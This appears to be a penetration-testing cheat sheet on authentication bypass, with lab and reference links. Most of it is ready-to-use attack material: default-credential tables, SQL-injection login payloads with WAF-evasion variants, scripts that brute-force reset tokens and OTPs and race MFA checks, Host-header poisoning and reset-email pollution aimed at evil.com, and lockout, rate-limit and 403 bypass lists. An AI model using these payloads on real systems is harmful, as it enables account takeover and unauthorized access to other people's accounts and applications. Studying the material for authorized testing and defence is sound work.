# Authentication Bypass

> Authentication bypass vulnerabilities allow attackers to gain unauthorized access to applications, systems, or accounts without providing valid credentials. These flaws arise from insecure implementation of login mechanisms, password reset flows, multi-factor authentication, session management, and access control logic. Authentication bypass is consistently ranked among the most critical web application vulnerabilities (OWASP Top 10 A07:2021 — Identification and Authentication Failures).

## Summary

* [Tools](#tools)
* [Default Credentials](#default-credentials)
* [SQL Injection in Login Forms](#sql-injection-in-login-forms)
* [Password Reset Vulnerabilities](#password-reset-vulnerabilities)
    * [Predictable Reset Tokens](#predictable-reset-tokens)
    * [Host Header Poisoning](#host-header-poisoning)
    * [Email Parameter Pollution](#email-parameter-pollution)
    * [Token Leakage via Referer](#token-leakage-via-referer)
* [Multi-Factor Authentication Bypass](#multi-factor-authentication-bypass)
    * [Response Manipulation](#response-manipulation)
    * [Backup Code Abuse](#backup-code-abuse)
    * [Race Conditions](#race-conditions)
    * [Channel Switching](#channel-switching)
    * [Brute Force OTP](#brute-force-otp)
* [Rate Limiting Bypass](#rate-limiting-bypass)
    * [IP Rotation via Headers](#ip-rotation-via-headers)
    * [Endpoint Variation](#endpoint-variation)
* [Account Lockout Bypass](#account-lockout-bypass)
* [Registration and Signup Vulnerabilities](#registration-and-signup-vulnerabilities)
* [Session Fixation](#session-fixation)
* [Remember-Me Token Attacks](#remember-me-token-attacks)
* [Authentication Logic Flaws](#authentication-logic-flaws)
    * [HTTP Verb Tampering](#http-verb-tampering)
    * [Parameter Manipulation](#parameter-manipulation)
    * [Forced Browsing](#forced-browsing)
    * [Response Status Code Manipulation](#response-status-code-manipulation)
* [401/403 Bypass Techniques](#401403-bypass-techniques)
* [Labs](#labs)
* [References](#references)


## Tools

* [vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra) — Fast and flexible online password brute-forcing tool
* [danielmiessler/SecLists](https://github.com/danielmiessler/SecLists) — Default credentials, usernames, and password lists
* [ztgrace/changeme](https://github.com/ztgrace/changeme) — Default credential scanner
* [x90skysn3k/brutespray](https://github.com/x90skysn3k/brutespray) — Brute-force from Nmap output with default creds
* [seclists/Passwords/Default-Credentials](https://github.com/danielmiessler/SecLists/tree/master/Passwords/Default-Credentials) — Curated default credential database
* [1N3/BruteX](https://github.com/1N3/BruteX) — Automated brute-force on all services running on a target
* [ekultek/whatbreach](https://github.com/ekultek/whatbreach) — OSINT tool to find breached emails/credentials


## Default Credentials

Many appliances, IoT devices, routers, CMS platforms, and enterprise software ship with default or well-known credentials. Always test these before attempting brute force.

| Product / Service | Username | Password |
|---|---|---|
| Apache Tomcat | tomcat | tomcat |
| Apache Tomcat | admin | admin |
| Jenkins | admin | admin |
| Grafana | admin | admin |
| pgAdmin | admin@admin.com | admin |
| phpMyAdmin | root | (empty) |
| WordPress | admin | admin |
| Joomla | admin | admin |
| Drupal | admin | admin |
| MongoDB | (none) | (none) |
| Redis | (none) | (none) |
| Elasticsearch | elastic | changeme |
| RabbitMQ | guest | guest |
| Cisco IOS | cisco | cisco |
| Fortinet FortiGate | admin | (empty) |
| HP iLO | Administrator | (random on sticker) |
| Dell iDRAC | root | calvin |
| Ubiquiti UniFi | ubnt | ubnt |
| MikroTik | admin | (empty) |
| Spring Boot Actuator | (none) | (none — often unauthenticated) |

**Credential databases to consult:**

```
https://github.com/danielmiessler/SecLists/tree/master/Passwords/Default-Credentials
https://cirt.net/passwords
https://www.defaultpassword.com/
https://datarecovery.com/rd/default-passwords/
```


## SQL Injection in Login Forms

Authentication forms that concatenate user input directly into SQL queries are vulnerable to injection-based bypass.

```sql
-- Classic login bypass
admin' --
admin' #
admin'/*
' OR 1=1 --
' OR 1=1 #
' OR '1'='1
') OR ('1'='1
' OR 1=1 LIMIT 1 --

-- Bypass with specific user
' UNION SELECT 1,'admin','password_hash' --
' UNION SELECT NULL,NULL,'admin' --

-- Time-based blind (verify injectable)
admin' AND SLEEP(5) --
admin' WAITFOR DELAY '0:0:5' --

-- Second-order injection in registration
-- Register with username: admin'--
-- Then login normally — the stored username breaks the query
```

**WAF bypass variants:**

```sql
admin'/**/OR/**/1=1--
admin'%09OR%091=1--
admin' oR 1=1 --
admin'||'1'='1
```


## Password Reset Vulnerabilities

### Predictable Reset Tokens

Weak token generation allows attackers to predict or brute-force password reset tokens.

```python
# Weak: timestamp-based tokens
import hashlib, time
token = hashlib.md5(str(int(time.time())).encode()).hexdigest()

# Weak: sequential/user-based tokens
token = base64.b64encode(f"{user_id}:{timestamp}".encode())

# Weak: short numeric tokens
token = random.randint(100000, 999999)  # Only 900K possibilities
```

**Exploitation:**

```bash
# Brute-force timestamp-based tokens (narrow window)
for ts in $(seq $(($(date +%s) - 300)) $(($(date +%s)))); do
    token=$(echo -n "$ts" | md5sum | cut -d' ' -f1)
    curl -s "https://target.com/reset?token=$token" | grep -q "New Password" && echo "VALID: $token ($ts)"
done

# Brute-force short numeric tokens
ffuf -u "https://target.com/api/reset-password" \
     -X POST -H "Content-Type: application/json" \
     -d '{"token":"FUZZ","password":"Pwned123!"}' \
     -w /usr/share/seclists/Fuzzing/6-digits-000000-999999.txt \
     -mc 200
```

### Host Header Poisoning

When the application uses the `Host` header to build the password reset link, an attacker can intercept the token.

```http
POST /forgot-password HTTP/1.1
Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=victim@example.com
```

The victim receives a reset email pointing to `https://evil.com/reset?token=SECRET_TOKEN`.

**Variants:**

```http
Host: target.com
X-Forwarded-Host: evil.com

Host: target.com
X-Host: evil.com

Host: target.com
X-Forwarded-Server: evil.com

Host: target.com
Forwarded: host=evil.com

Host: evil.com
X-Original-URL: /forgot-password
```

### Email Parameter Pollution

Manipulating the email parameter to receive the reset token at an attacker-controlled address while resetting the victim's password.

```http
# Array parameter
email=victim@target.com&email=attacker@evil.com

# CC/BCC injection
email=victim@target.com%0aCc:attacker@evil.com
email=victim@target.com%0aBcc:attacker@evil.com

# Separator tricks
email=victim@target.com,attacker@evil.com
email=victim@target.com;attacker@evil.com
email=victim@target.com|attacker@evil.com

# JSON arrays
{"email": ["victim@target.com", "attacker@evil.com"]}

# Subdomain trick
email=victim@target.com.evil.com
```

### Token Leakage via Referer

If the password reset page loads external resources (analytics, CDNs, images), the token leaks via the `Referer` header.

```
1. Victim clicks: https://target.com/reset?token=abc123
2. Page loads: <script src="https://analytics.example.com/track.js">
3. Referer sent: https://target.com/reset?token=abc123
4. Attacker with access to analytics sees the token
```


## Multi-Factor Authentication Bypass

### Response Manipulation

Intercept the MFA verification response and modify the status to bypass the check.

```http
-- Original response (incorrect code)
HTTP/1.1 200 OK
{"success": false, "message": "Invalid code"}

-- Modified response
HTTP/1.1 200 OK
{"success": true, "message": "Valid code"}
```

**Steps with Burp Suite:**
1. Enter any MFA code
2. Intercept the response in Burp
3. Change `"success": false` → `"success": true`
4. Change HTTP status `403` → `200` if applicable
5. Forward the modified response

### Backup Code Abuse

```
# Backup codes are often:
- Not rate-limited
- Not invalidated after use
- Predictable format (8-digit alphanumeric)
- Stored in plaintext

# Test for reuse
1. Use a valid backup code
2. Try using the same code again
3. If accepted — codes are not invalidated

# Brute-force short backup codes
hydra -l user@target.com -P backup_codes.txt target.com https-post-form \
  "/api/mfa/verify:code=^PASS^:Invalid code"
```

### Race Conditions

Submit multiple MFA verification requests simultaneously to exploit TOCTOU (time-of-check/time-of-use) vulnerabilities.

```python
import threading, requests

url = "https://target.com/api/mfa/verify"
cookies = {"session": "VALID_SESSION"}

def try_code(code):
    r = requests.post(url, json={"code": str(code).zfill(6)}, cookies=cookies)
    if "success" in r.text:
        print(f"VALID: {code}")

# Send 100 requests simultaneously
threads = []
for code in range(0, 100):
    t = threading.Thread(target=try_code, args=(code,))
    threads.append(t)
    t.start()
for t in threads:
    t.join()
```

### Channel Switching

Switch the MFA delivery channel to bypass restrictions on the primary channel.

```http
# Original: SMS-based MFA
POST /api/mfa/verify
{"method": "sms", "code": "123456"}

# Switch to email (may have different rate limits or weaker verification)
POST /api/mfa/verify
{"method": "email", "code": "123456"}

# Switch to voice call
POST /api/mfa/verify
{"method": "voice", "code": "123456"}

# Skip MFA entirely by removing the parameter
POST /api/mfa/verify
{"code": "123456"}
# (omit "method" — may default to no verification)
```

### Brute Force OTP

```bash
# Standard 6-digit OTP brute force
ffuf -u https://target.com/api/verify-otp \
     -X POST -H "Content-Type: application/json" \
     -d '{"otp":"FUZZ"}' \
     -w /usr/share/seclists/Fuzzing/6-digits-000000-999999.txt \
     -mc 200 -t 50

# 4-digit OTP (only 10,000 combinations)
for i in $(seq -w 0000 9999); do
    curl -s -X POST https://target.com/verify \
         -d "otp=$i" -H "Cookie: session=abc" | grep -q "success" && echo "OTP: $i" && break
done

# IP rotation to bypass rate limits
ffuf -u https://target.com/api/verify-otp \
     -X POST -H "Content-Type: application/json" \
     -H "X-Forwarded-For: FUZZ2" \
     -d '{"otp":"FUZZ"}' \
     -w otps.txt:FUZZ -w ips.txt:FUZZ2 \
     -mc 200
```


## Rate Limiting Bypass

### IP Rotation via Headers

```http
X-Forwarded-For: 127.0.0.1
X-Forwarded-For: 10.0.0.1
X-Forwarded-For: 192.168.1.1
X-Client-IP: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
Forwarded: for=127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-ProxyUser-Ip: 127.0.0.1
X-Original-Forwarded-For: 127.0.0.1
Client-IP: 127.0.0.1
Cluster-Client-IP: 127.0.0.1
Fastly-Client-IP: 127.0.0.1
X-Cluster-Client-IP: 127.0.0.1
```

### Endpoint Variation

```http
# Different path casing
POST /api/login
POST /api/Login
POST /api/LOGIN
POST /Api/Login

# Adding parameters
POST /api/login?dummy=1
POST /api/login#
POST /api/login/
POST /api/login/.

# Different content types
Content-Type: application/json        → {"user":"admin","pass":"test"}
Content-Type: application/xml         → <user>admin</user><pass>test</pass>
Content-Type: application/x-www-form-urlencoded → user=admin&pass=test

# Unicode/encoding tricks
POST /api/%6Cogin
POST /api/l%6Fgin

# HTTP method override
POST /api/login
X-HTTP-Method-Override: PUT
```


## Account Lockout Bypass

```
1. Lock the victim's account with failed attempts
2. Trigger an account unlock (password reset, support, time-based)
3. Brute force during the unlock window

# Test if lockout resets on successful login
# Some apps reset the counter on any valid authentication,
# allowing alternating valid/invalid attempts

# Null byte or special characters in username
admin%00         (null byte → may match "admin")
admin\x00
admin%20         (trailing space)
Admin            (case variation may bypass per-user counters)

# IP-based lockout bypass with header rotation
for ip in $(seq 1 255); do
    curl -s -X POST https://target.com/login \
         -H "X-Forwarded-For: 10.0.0.$ip" \
         -d "user=admin&pass=password$ip"
done
```


## Registration and Signup Vulnerabilities

```http
# Register as an existing user (case tricks)
POST /api/register
{"username": "Admin", "password": "attacker123"}
{"username": "admin ", "password": "attacker123"}   # trailing space
{"username": " admin", "password": "attacker123"}   # leading space
{"username": "admın", "password": "attacker123"} # Unicode dotless i

# Duplicate email registration
{"email": "admin@target.com", "password": "attacker123"}

# Mass assignment in registration
{"username": "attacker", "password": "test", "role": "admin"}
{"username": "attacker", "password": "test", "isAdmin": true}
{"username": "attacker", "password": "test", "is_verified": true}
{"username": "attacker", "password": "test", "account_type": "premium"}

# Email verification bypass
1. Register with attacker@evil.com
2. Change email to victim@target.com before verification
3. Verify with original token — may set victim's email as verified

# Invite-only bypass
1. Capture the invite URL format: /register?invite=BASE64_TOKEN
2. Brute-force or predict the token
3. Register without a legitimate invitation
```


## Session Fixation

```
1. Attacker obtains a valid session ID from the application
2. Attacker sends the victim a link with the fixed session:
   https://target.com/login?PHPSESSID=attacker_known_session
3. Victim logs in using the link
4. Attacker uses the same session ID — now authenticated as victim

# Via URL parameter
https://target.com/login;jsessionid=FIXED_SESSION_ID

# Via meta tag injection (if stored XSS exists)
<meta http-equiv="Set-Cookie" content="PHPSESSID=FIXED_SESSION_ID">

# Via cross-subdomain cookie
document.cookie = "session=FIXED_ID; domain=.target.com; path=/"
```

**Mitigation check:** Verify the application regenerates the session ID after successful authentication.


## Remember-Me Token Attacks

```
# Predictable remember-me tokens
# Common weak patterns:
base64(username:timestamp)
md5(username)
base64(username:md5(password))
username + ":" + sequential_number

# Decode and analyze
echo "YWRtaW46MTcwMDAwMDAwMA==" | base64 -d
# Output: admin:1700000000

# Forge a token for another user
echo -n "victim:$(date +%s)" | base64
# Use this as the remember-me cookie

# Cookie not bound to IP/User-Agent
1. Capture a valid remember-me cookie
2. Replay from a different IP and User-Agent
3. If accepted — cookie is not properly bound

# Persistent cookies with no expiration
1. Capture remember-me cookie
2. Wait beyond stated expiration
3. Replay — cookie may still be valid
```


## Authentication Logic Flaws

### HTTP Verb Tampering

```http
# Restricted endpoint returns 403 on GET
GET /admin HTTP/1.1 → 403 Forbidden

# Try alternative HTTP methods
POST /admin HTTP/1.1 → 200 OK
PUT /admin HTTP/1.1 → 200 OK
PATCH /admin HTTP/1.1 → 200 OK
DELETE /admin HTTP/1.1 → 200 OK
HEAD /admin HTTP/1.1 → 200 OK
OPTIONS /admin HTTP/1.1 → 200 OK
TRACE /admin HTTP/1.1 → 200 OK

# Non-standard methods
PROPFIND /admin HTTP/1.1
CONNECT /admin HTTP/1.1
FOO /admin HTTP/1.1   # Custom/unrecognized method may bypass filters
```

### Parameter Manipulation

```http
# Step-based authentication bypass
# Skip step 2 (MFA) by going directly to step 3
POST /auth/step1 → {"status": "ok", "next": "/auth/step2"}
POST /auth/step3 → may work without completing step2

# Role/privilege parameters
POST /api/login
{"username": "user", "password": "pass", "admin": true}
{"username": "user", "password": "pass", "role": "administrator"}
{"username": "user", "password": "pass", "access_level": 9}

# Negative or boundary values
{"user_id": -1}        # May resolve to admin
{"user_id": 0}         # Default/root user
{"user_id": 99999999}  # Non-existent → may default to admin
```

### Forced Browsing

```bash
# Access authenticated pages directly
curl https://target.com/admin/dashboard
curl https://target.com/api/v1/users
curl https://target.com/internal/config
curl https://target.com/debug/vars
curl https://target.com/actuator/env

# Common unauthenticated endpoints
/robots.txt
/sitemap.xml
/.well-known/
/swagger-ui.html
/api-docs
/graphql (introspection)
/wp-json/wp/v2/users
/.git/config
/server-status
/server-info
```

### Response Status Code Manipulation

```
# Intercept 302 redirect to login and change to 200
1. Access /admin → 302 → /login
2. Intercept response in Burp
3. Change 302 to 200
4. Remove Location header
5. The admin page content may be in the response body

# Intercept 401/403 and change to 200
HTTP/1.1 403 Forbidden → HTTP/1.1 200 OK
```


## 401/403 Bypass Techniques

```http
# Path manipulation
/admin → 403
/Admin → 200
/ADMIN → 200
/admin/ → 200
/admin/. → 200
//admin → 200
/./admin → 200
/admin..;/ → 200
/%2f/admin → 200
/admin%20 → 200
/admin%09 → 200
/%61dmin → 200
/%2561dmin → 200 (double encoding)

# Header-based bypass
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1
X-Forwarded-For: 127.0.0.1
X-Forwarded-Host: localhost
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1

# Protocol/port variation
http://target.com/admin → 403
https://target.com/admin → 200

# HTTP version downgrade
GET /admin HTTP/1.0
(HTTP/1.0 may bypass middleware expecting HTTP/1.1)

# Wildcard matching bypass
/admin* → 403
/admin/anything/../target → may bypass the rule
```


## Labs

* [PortSwigger Web Security Academy — Authentication](https://portswigger.net/web-security/authentication)
* [PortSwigger — Password Reset Broken Logic](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-broken-logic)
* [PortSwigger — 2FA Bypass](https://portswigger.net/web-security/authentication/multi-factor/lab-2fa-simple-bypass)
* [PortSwigger — Brute-force Stay-Logged-In Cookie](https://portswigger.net/web-security/authentication/other-mechanisms/lab-brute-forcing-a-stay-logged-in-cookie)
* [OWASP WebGoat — Authentication Flaws](https://owasp.org/www-project-webgoat/)
* [HackTheBox — Various authentication bypass machines](https://www.hackthebox.com/)
* [TryHackMe — Authentication Bypass Room](https://tryhackme.com/)


## References

* [OWASP Testing Guide — Authentication Testing](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/)
* [OWASP Top 10 A07:2021 — Identification and Authentication Failures](https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/)
* [HackTricks — Login Bypass](https://book.hacktricks.xyz/pentesting-web/login-bypass)
* [HackTricks — Reset Password](https://book.hacktricks.xyz/pentesting-web/reset-password)
* [HackTricks — 2FA Bypass](https://book.hacktricks.xyz/pentesting-web/2fa-bypass)
* [PayloadsAllTheThings — Authentication Bypass](https://github.com/swisskyrepo/PayloadsAllTheThings)
* [PortSwigger — Authentication Vulnerabilities](https://portswigger.net/web-security/authentication)
* [Bug Bounty Playbook — Authentication](https://payhip.com/b/wAoh)
